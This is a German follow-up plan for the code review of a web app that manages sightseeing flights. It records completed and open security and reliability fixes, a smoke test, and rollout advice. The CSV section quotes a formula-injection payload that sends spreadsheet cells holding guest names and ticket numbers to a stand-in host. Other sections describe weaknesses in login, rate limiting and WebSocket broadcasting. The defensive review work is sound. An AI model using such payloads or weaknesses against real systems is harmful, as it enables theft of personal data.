# Folgeplan: was aus der Behebung der 13 Review-Befunde offen bleibt

Erstellt: 2026-09-06 · Branch `fix/review-befunde` · Vorgänger: [2026-09-04-review-fixes.md](2026-09-04-review-fixes.md)

Das Vorhaben wurde nach AP6 bewusst beendet. Dieses Dokument hält fest, **was fertig ist**, **was
liegen bleibt** und **was die Abnahmen zusätzlich gefunden haben** — damit nichts davon nur in
Protokollen steht.

Alle Befunde stammen aus den Abnahmen und sind dort jeweils reproduziert worden, sofern nicht anders
vermerkt.

---

## Erledigt

| Paket | Inhalt | Commit |
|---|---|---|
| AP0 | Testbasis mit `node --test`, keine neue Abhängigkeit | `2872985` |
| AP5 | Passwortwechsel verlangt das aktuelle Passwort | `7057821` |
| AP1 | W&B-Editor schreibt keinen Betriebszustand mehr zurück | `5b71ee4` |
| AP2 | Gruppe im Flug nicht verschiebbar, Reducer gegen Altdaten gehärtet | `028216b` |
| AP4 | Admin-Aktionen der Flottenverwaltung für `dispatch` gesperrt | `8961561` |
| AP10 | `GroupRow` gehoistet, Sperrzeit-Feedback, toter Code entfernt | `001f081` |
| AP6 | Benutzernamen normalisiert, Altbestand migriert | *siehe Abnahmestand* |

Damit sind **elf der dreizehn Review-Befunde** behoben: 1, 2a, 3, 4, 5, 7, 11, 12, 13 vollständig,
sowie die Testlücken, die erst durch die Arbeit sichtbar wurden.

Offen aus der ursprünglichen Liste: **Befund 2b** (Server verwirft Aktionen stumm), **6** (Schriften),
**8** (doppelter WebSocket-Connect), **9** (CSV-Formel-Injection), **10** (`TRUST_PROXY`).

---

## Nicht umgesetzte Arbeitspakete

### AP3 — Server meldet Ablehnungen, Client resynchronisiert (Befunde 2b, 8) · **höchste Priorität**

Der Server verwirft unerlaubte Aktionen im WebSocket-Handler mit einem nackten `return` — kein Fehler,
kein Broadcast. Der Client hat sie über `dispatch()` aber bereits optimistisch angewandt. Der falsche
Wert bleibt auf diesem Gerät stehen, **bis irgendein anderer Nutzer irgendeine erlaubte Aktion
ausführt** oder die Seite neu geladen wird. Bei einer Veranstaltung kann das Minuten dauern.

AP4 hat die *versehentliche* Auslösung beseitigt — es gibt für `dispatch` keinen UI-Pfad mehr zu den
sechs Admin-Aktionen. Das Modell selbst ist unangetastet. Der AP4-Tester dazu wörtlich:

> AP4 verbessert die Lage real, löst das Problem aber nicht. […] Für ein W&B-Werkzeug heißt das:
> **AP4 sollte nicht ohne AP3 ausgerollt werden.**

Der Umfang von AP3 ist inzwischen größer als im Ursprungsplan. Dazugekommen sind vier Befunde aus drei
verschiedenen Abnahmen:

**a) `try/catch` um `applyAction` und ein `uncaughtException`-Handler.**
Von zwei Testern unabhängig empfohlen. `applyAction` läuft im WebSocket-Handler ohne Absicherung, und
es gibt keinen `uncaughtException`-Handler — jeder `TypeError` aus dem Reducer beendet den Prozess mit
Exit 1 und legt das Board für alle Tablets still. Der AP1-Tester hat das mit einem Nachbau des
Handlers vorgeführt. AP1 und AP2 haben die damals bekannten Wurfstellen beseitigt, aber:

> Der billige Schutz (`try/catch` + `uncaughtException`) schließt die ganze Klasse, auch die Reste,
> die kein Reducer-Guard erwischt. — AP2-Abnahme

**b) `importFleet` vergiftet die Flotte dauerhaft.**
`applyAction(fleet, {type:"importFleet", fleet:[null]})` → `[null]`; jede Folgeaktion wirft
`TypeError: Cannot read properties of null (reading 'id')`. Über die Oberfläche ist der Import
normalisiert, ungefiltert bleiben nur `null` **innerhalb** eines Backlogs und `active: {passengers: 5}`.
Entscheidend: `persist()` schreibt `state.fleet` unbesehen und `loadState()` prüft nur
`Array.isArray(raw.fleet) && raw.fleet.length` — **eine vergiftete Flotte überlebt den Neustart.** Der
Prozess stirbt nach jedem Restart erneut bei der ersten Aktion, bis jemand `board.json` von Hand
repariert. Ort: `src/boardLogic.js` (`importFleet`), `server/server.js` (`persist`/`loadState`).

**c) Ein Rollenwechsel erreicht den Client nie.**
Wird ein angemeldeter Admin zur Laufzeit auf `dispatch` herabgestuft, bleibt sein `role`-State auf
`"admin"`. Die Rolle wird nur aus der Login-Antwort und aus der **einen** socket-eigenen
`state`-Nachricht nach der WS-Auth gesetzt; der reguläre `broadcast()` sendet `{type:"state", fleet,
config}` **ohne** `role`, und `PUT /api/users/:id/role` benachrichtigt niemanden. Alle sechs
Admin-Buttons bleiben sichtbar und klickbar — der ursprüngliche Befund 2a, nur über einen anderen Weg.

**d) `broadcast()` sendet an nicht authentifizierte Sockets.**
`broadcastPresence()` prüft `c._user`, `broadcast()` nicht. Wer einen WebSocket öffnet und die
`auth`-Nachricht innerhalb der 5-Sekunden-Frist einfach nicht sendet, bekommt bei der nächsten Aktion
eines berechtigten Nutzers den vollen Flottenstand — **inklusive Gästenamen und Ticketnummern**. Bei
einer Anwendung, deren README DSGVO ausdrücklich behandelt, ist das kein Detail.

Verwandt, aus der AP5-Abnahme: Ein Nutzer mit `mustChangePassword` bekommt über den WebSocket
ebenfalls den vollen Board-Stand, bevor er sein Passwort geändert hat — die Auth-Nachricht prüft das
Flag nicht, erst Aktionen werden gesperrt. Und nach einem Browser-Reload wirkt das Board für ihn
optisch entsperrt, weil die Restore-Wirkung `mustChange` nicht setzt; serverseitig bleibt es dicht,
der Client wendet Aktionen aber optimistisch an und zeigt kurzzeitig einen falschen Stand.

### AP7 — `TRUST_PROXY` (Befund 10)
`app.set("trust proxy", 1)` lässt `req.ip` aus `X-Forwarded-For` stammen. Im dokumentierten lokalen
Betrieb kann der Header frei gesetzt werden, das Limit von 8 Fehlversuchen greift nie, und die Map
`loginFails` wächst unbegrenzt. Plan: an eine Umgebungsvariable hängen (Default aus), Rate-Limit-Logik
nach `server/loginLimiter.js` auslagern und testbar machen, `pruneLoginFails` in den bestehenden
Stunden-Interval einhängen, README-Abschnitt „Umgebungsvariablen".

**Achtung beim Ausrollen:** Ohne `TRUST_PROXY=1` in konsoleH zählt das Rate-Limit alle Nutzer auf einen
Zähler **und** HSTS entfällt, weil `req.secure` dann false ist.

Zusätzlich hier einzuordnen:
- **Kein Rate-Limit auf `PUT /api/users/:id/password`.** Gemessen: 12 Fehlversuche mit falschem
  `currentPassword` in 215 ms, keine Sperre. Seit der AP5-Nacharbeit immerhin als
  `user_password_fail` im Audit-Log. Nebeneffekt: jeder Versuch blockiert den Event-Loop ~18 ms durch
  PBKDF2 — ein DoS-Hebel.
- **Express liefert Stacktraces mit absoluten Serverpfaden aus.** Bei kaputtem JSON oder zu großem
  Body antwortet der Default-Handler mit HTML inklusive `err.stack`, solange `NODE_ENV` nicht auf
  `production` steht. Betrifft **jede** Route. Fix: eigener Error-Handler oder `NODE_ENV=production`
  im Deployment.
- **`POST /api/login` mit nicht-String-Benutzernamen** meldet an, weil `findByName` über
  `String(name || "")` castet — `{"username":["admin"],"password":"<richtig>"}` funktioniert. Kein
  Rechte- oder Sperrproblem, aber inkonsistent zur Typprüfung, die AP5 und AP6 eingeführt haben.
  `findByName` wird in AP7 ohnehin berührt.

### AP8 — Schriften lokal ausliefern (Befund 6)
Das `@import` für Google Fonts steht rund 35 Regeln zu spät im CSS-Template-String und wird nach
CSS 2.1 §6.3 verworfen; `index.html` hat keinen `<link>` als Ersatz. Oswald, Inter und JetBrains Mono
laden also **nie**, Deklarationen ohne Fallback-Stack fallen auf die Browser-Standardschrift zurück.

Der Projektleiter hat sich ausdrücklich **gegen** den Einzeiler entschieden, das `@import` nach oben zu
ziehen: Das würde erst herstellen, was die Anwendung heute nur versehentlich vermeidet — die
Übertragung der IP jedes Nutzers an Google bei jedem Seitenaufruf. Empfohlen ist stattdessen, die
Schriften als woff2 lokal auszuliefern (Vite-Asset-Import, `@font-face` am Anfang des CSS-Strings,
Fallback-Stacks überall, SIL-OFL-Lizenzen mit ablegen). Nebeneffekt: CSP wird damit zu einem simplen
`font-src 'self'` statt einer Ausnahmeliste, und das Board hängt am Flugplatz nicht an einem externen
CDN.

### AP9 — CSV-Export gegen Formel-Injection (Befund 9)
`esc()` quotet nur bei `"`, `;` und Zeilenumbruch, neutralisiert aber keine führenden `=`, `+`, `-`,
`@`. Ein Buchungsname wie `=HYPERLINK("http://x.example/"&A1&B1,"Klicken")` landet unverändert in der
CSV und wird beim Öffnen in Excel oder LibreOffice als Formel ausgewertet — inklusive Abfluss von
Nachbarzellen (Ticketnummern, Gästenamen) an eine fremde URL. Die Exporte enthalten personenbezogene
Daten. Plan: reines Modul `src/csv.js` mit `csvCell`/`toCsv`, beide `esc`-Duplikate ersetzen, reine
Zahlen weiterhin unpräfixiert lassen, damit die Ø-Spalten Zahlen bleiben.

---

## Weitere Befunde aus den Abnahmen

Nach Schwere, innerhalb der Stufen nach Fundort.

### Wichtig

**Eine Gruppe kann sich verdoppeln.** `moveGroup` mit `fromWhere:"backlog"` prüft nicht, ob die Gruppe
inzwischen fliegt. Ablauf: Tablet A öffnet „Verschieben" für eine Backlog-Gruppe, Tablet B landet, holt
sie ins Briefing und startet, dann sendet A ab. Danach steht die Gruppe gleichzeitig in der Luft und im
Ziel-Backlog und kann nach der Landung ein zweites Mal fliegen — doppelte Zählung. Das AP2-No-op greift
nicht, weil es an `fromWhere === "active"` hängt. Ort: `src/boardLogic.js`, `moveGroup`.

**Die UI-Ebene wurde von keinem Tester im Browser geprüft.** Keiner hatte ein Browser-Werkzeug. Zwei
Abnahmen haben das über SSR-Rendering mit `react-dom/server` weitgehend aufgefangen — AP4 und AP10 sind
dadurch besser belegt als üblich. Ein **einfacher Rauchtest wurde nachträglich vom Koordinator
durchgeführt** (siehe unten); der Zwei-Browser-Test steht weiterhin aus.

### Rauchtest vom 2026-09-06 (ein Browser, frischer Build, leeres `data/`)

Bestanden:

| Schritt | Ergebnis |
|---|---|
| Anmeldung `admin/admin` | Zwangswechsel erscheint, mit dem Feld „Aktuelles Passwort" |
| Falsches altes Passwort | „Aktuelles Passwort falsch", abgelehnt |
| Placeholder im Feld „Neues Passwort" | „mind. 8 Zeichen" |
| Board nach dem Wechsel | lädt, WebSocket verbunden, beide Beispielflieger sichtbar |
| W&B-Rechnung | 82-kg-Gast → D-KEWW 757/770 kg (98 %), Empfehlung zuerst, beide Flieger als Option |
| Buchung → Briefing → Start → Landung | vollständig, Zähler auf 1 Flug / 1 Gast |
| `data/board.json` | `flightLog` mit `createdTs`, `briefingTs`, `takeoffTs`, `landTs`; Umlaute erhalten |
| `data/audit.log` | vollständig, inklusive `user_password_fail` |
| Rolle `dispatch` (AP4) | Zahnrad da, Benutzerverwaltung weg, Anlegen/Löschen/Import weg, alle drei Exporte da, W&B-Editor 16/16 Felder `disabled`, kein Speichern-Button, Hinweis „Nur Admins können W&B-Werte ändern." |

Genau ein Konsolenfehler: ein `403` während des erzwungenen Passwortwechsels — das ist die Sperre, die
greifen soll.

**Weiterhin ungeprüft:** Live-Sync unter echter Gleichzeitigkeit (zwei Browser), der
Beladeplan-Druck über `printLoadSheet` (Auto-Druck war für den Test abgeschaltet, weil ein
Druckdialog die Automatisierung blockiert), die Migration gegen eine **echte** produktive
`users.json`, Fokuserhalt über den Sekundentakt, das Verhalten auf einem Tablet-Viewport, die
Zahnrad-Sichtbarkeit für `kasse`/`groundcrew`/`viewer` und die realen CSV-Downloads.

### Gering

**`startNow` ohne Gruppe erzeugt einen Phantomflug in der Statistik.** `startNow` → `takeoff` → `land`
ergibt `flights: 1` und einen `flightLog`-Eintrag mit leeren Feldern — eine leere Zeile in der
Detailstatistik-CSV. Nur über eine gefälschte WS-Nachricht erreichbar (`dispatch`/`kasse`), die UI
sendet immer eine Gruppe.

**Client und Server rechnen bei `undefined`-Werten unterschiedlich.** `pickEditableAircraft` legt einen
Schlüssel immer an, auch wenn der Wert `undefined` ist. `JSON.stringify` wirft ihn beim Senden raus —
clientseitig ist `k in a.ac` also `true`, serverseitig `false`. Heilt sich beim nächsten Broadcast,
wird aber scharf, sobald ein optionales Feld in die Whitelist kommt.

**Sperrzeit mit leerem Zeitfeld.** Startfeld leer, Ende `14:25` → `onAddBlock({start:"",end:"14:25"})`.
`hmToMs("")` fällt auf `"0:0"` zurück, die Prüfung greift nicht, und daraus wird eine Sperre
`00:00–14:25`, die den Flieger für den halben Tag blockiert. Vorbestehend.

**Fehlermeldung der Sperrzeit bleibt stehen**, wenn danach `+5/+15/+30 min` erfolgreich sperrt oder die
Werte korrigiert werden — `bError` wird nur auf dem regulären Erfolgspfad zurückgesetzt.

**`await r.json()` im `ChangePasswordModal` ohne `try`.** Antwortet der Server oder ein vorgelagerter
Proxy mit HTML, wirft `json()`, `setError` wird nie erreicht und der „Speichern"-Knopf wirkt tot. Über
die normale UI nicht auslösbar.

**Sperrzeiten über Mitternacht sind konstruktionsbedingt nicht darstellbar.** `hmToMs` legt beide Zeiten
auf den heutigen Tag. AP10 macht die Grenze in der Fehlermeldung sichtbar; der Hinweis im README unter
„Gut zu wissen" fehlt noch.

**`role`-Prop von `DetailModal` wird nicht verwendet.** Vorbestehend, trivial.

**Die Kopfzeile läuft bei rund 768 px Breite horizontal über.** Gemessen: bei einem 768-px-Viewport ist
`document.documentElement.scrollWidth` 867, Verursacher ist `.rb-actions` (Ansichtsumschalter, Uhr,
Verbindungsanzeige, Rollen-Chip und sechs Symbolbuttons) mit 835 px. Die Media Query, die den Kopf
umbricht, greift erst bei `max-width: 760px` — dazwischen liegt ein Bereich, in dem sich die Leiste
weder umbricht noch passt. Betrifft Tablets im Hochformat. Vorbestehend, unabhängig von den hier
behobenen Befunden; gegengeprüft, indem derselbe Viewport mit und ohne die spätere Versionsanzeige
gemessen wurde (ohne sie war der Überlauf mit 867 px sogar größer).

**Keine Sperre gegen gleichzeitige Migrationen.** Zwei Serverprozesse, die gleichzeitig starten, können
beide migrieren. Das Ergebnis ist wegen der Determinismus-Eigenschaft identisch, und der `.tmp`-Name ist
seit der AP6-Nacharbeit prozesseindeutig — eine echte Lock-Logik gibt es aber nicht.

**`kannAnmelden` hält kaputte, aber `:`-haltige Hashes für anmeldbar.** Ein Konto mit
`passwordHash: "abc:"`, `":"`, `":abc"` oder `"a:b:c"` zählt als vollwertiger Admin, obwohl es sich
nicht anmelden kann — der Schutz „letzter Admin kann nicht herabgestuft werden" greift dann nicht, und
danach gibt es keinen administrationsfähigen Zugang mehr. Die Gegenrichtung ist sauber: ein Konto, das
sich anmelden *kann*, wird nie fälschlich aussortiert, weil `verifyPwd` strengere Anforderungen stellt
als `kannAnmelden`. Solche Hashes erzeugt der Server nie selbst — sie entstehen nur durch Handeditieren
oder eine abgeschnittene Datei. Ort: `server/server.js`, `kannAnmelden`.

**Die Antwortzeit von `POST /api/login` verrät, ob ein Benutzername existiert.** Gemessen: 13,4 ms bei
existierendem Namen gegen 1,0 ms bei unbekanntem, weil PBKDF2 nur im ersten Fall gerechnet wird. Der
Statuscode ist seit AP6 identisch, der Zeitunterschied bleibt. Vorbestehend; durch die IP-Sperre
(8 Versuche pro 15 min) praktisch gedeckelt, und Benutzernamen sind auf einem Vereins-Board ohnehin
kein Geheimnis. Ort: `server/server.js`, Kurzschluss in der Login-Route.

**Kein Mindest-Passwort beim Anlegen.** `POST /api/users` prüft nur `typeof password === "string" &&
password`. Ein Admin kann ein Konto mit dem Passwort `"1"` anlegen; die 8-Zeichen-Regel gilt nur beim
Wechsel. Bis zum erzwungenen Erstwechsel steht das Konto mit einem Ein-Zeichen-Passwort im Netz,
geschützt nur durch die IP-Sperre.

**Keine `maxPayload` am WebSocketServer.** `setConfig` ist für `dispatch` erlaubt, und `applyConfig`
merged den Patch **ohne Whitelist** — ein Client kann beliebige Schlüssel in `config` schreiben, die
persistiert und an alle Tablets verteilt werden. Ohne `maxPayload` gilt die ws-Voreinstellung von
100 MiB; auch ein noch nicht authentifizierter Socket darf innerhalb der 5-Sekunden-Frist so viel
senden. Zwei kleine Gegenmaßnahmen: `maxPayload` setzen und `applyConfig` auf bekannte Schlüssel
beschränken.

**`pickEditableAircraft` ist ungleichmäßig abgesichert.** Die Funktion fängt `(d && d.wb)` ab,
dereferenziert zwei Zeilen später aber `d.cycleMin` ungeschützt — `pickEditableAircraft(null)` wirft.
Aktuell nicht erreichbar, aber genau die Ungleichmäßigkeit, die anderswo bewusst geschlossen wurde.

**Das README erwähnt den geänderten Passwortwechsel nicht.** Weder, dass der Selbstwechsel jetzt das
bisherige Passwort verlangt, noch dass beim erzwungenen Erstwechsel `admin` einzutippen ist. Das war
ein Punkt aus der Definition of Done von AP5 und ist offen geblieben.

**Der Hinweis zur Mitternachtsgrenze bei Sperrzeiten fehlt im README** (unter „Gut zu wissen"). AP10
macht die Grenze in der Fehlermeldung der Oberfläche sichtbar, die Dokumentation zieht nicht nach.

---

## Ein Fehler in der Commit-Aufteilung

`7057821` (AP5) enthält **nur die Server-Hälfte** des Passwortwechsels. Die Client-Hälfte — das Feld
„Aktuelles Passwort", `currentPassword` im Request-Body, der korrigierte Placeholder — liegt in
`5b71ee4` (AP1), weil beide Pakete dieselbe Datei angefasst haben und der Koordinator sie nicht
getrennt gestaged hat.

Am Branch-Tip ist alles konsistent. Aber **jeder Zwischenstand zwischen `7057821` und `5b71ee4` ist
kaputt**: Der Server verlangt `currentPassword`, der Client sendet keines — jeder Selbstwechsel endet
mit 400, auch der erzwungene Erstwechsel. Niemand käme über den Erststart hinaus.

Folgen:
- **Nur den Branch-Tip ausrollen**, nie einen einzelnen Commit.
- Die im Arbeitsplan vorgesehene Aufteilung „Release A = AP0–AP4, Release B = AP5–AP10" ist so nicht
  mehr durchführbar. Wer sie will, muss die beiden Commits vorher auseinandersortieren.

---

## Grundsätzliches, das über einzelne Befunde hinausgeht

**Das Sync-Modell hat keinen Konfliktnachweis.** „Optimistisch anwenden, letzte Aktion gewinnt, kein
Versionsstempel" ist die gemeinsame Ursache hinter Befund 1 und 2. AP1 und AP2 haben die konkreten
Schäden beseitigt, AP3 würde Divergenzen selbstheilend machen — beseitigt ist das Modellproblem damit
nicht. Sequenznummern oder Versionsstempel je Flugzeug wären der nächste Schritt, sind aber ein eigenes
Vorhaben.

**`src/RundflugBoard.jsx` hat rund 2100 Zeilen** und enthält UI, W&B-Rechnung, Druckansicht,
WebSocket-Client und das komplette CSS als Template-String. Ein Aufteilen wurde bewusst zurückgestellt,
weil ein Diff über die ganze Datei mit praktisch jedem Arbeitspaket kollidiert hätte. Nach diesem
Vorhaben ist der richtige Zeitpunkt.

**Es gibt keine Error Boundary.** Ein Fehler beim Rendern führt zur weißen Seite statt zu einem
kaputten Teilbereich. Bei einem Board, das am Flugplatz auf Tablets läuft, ist das der Unterschied
zwischen „ein Dialog geht nicht auf" und „das Board ist weg".

**`dispatch` darf weiterhin Gästedaten als CSV exportieren.** Die Exportbuttons sind kein Server-Recht,
sondern rein clientseitig. Ob das so gewollt ist, ist eine Frage an den Verein, keine technische.

**Versionsstände passen nicht zusammen:** `package.json` steht auf `3.0.0`, der neueste Tag ist
`v3.7.0`, das README nennt `v3.6.1` als Abzweigpunkt des PHP-Branches. Vor dem nächsten Tag klären.

**Branch `php-webhosting`** zweigt bei `v3.6.1` ab und enthält **keinen** der hier behobenen Befunde.
Falls er je reaktiviert wird, sind alle dreizehn dort erneut zu prüfen.

---

## Empfehlung für das Ausrollen

Vor jedem Release `data/board.json` und `data/users.json` sichern.

1. **Nicht ohne AP3 ausrollen**, wenn `dispatch`-Konten im Einsatz sind — die Begründung steht oben.
   Werden nur `admin`, `groundcrew` und `kasse` benutzt, ist der Stand deutlich besser als vorher.
2. **AP6 nicht am Veranstaltungstag ausrollen.** Die Migration benennt Konten um. Sie löscht nichts und
   legt vorher eine Sicherung an, aber der erste Start nach dem Deploy ist der falsche Moment für
   Überraschungen.
3. Nach dem Ausrollen **alle Tablets einmal neu laden** — `boardLogic.js` und `server.js` haben sich
   geändert, und ein alter Tab rechnet sonst anders als der Server.
4. Den Zwei-Browser-Rauchtest über den vollen Zyklus nachholen: Buchung mit Ticket, Namen und
   Kind-Flag → Backlog → Briefing mit Beladeplan-Druck → Start → Landung → Statistik und beide
   CSV-Exporte prüfen.
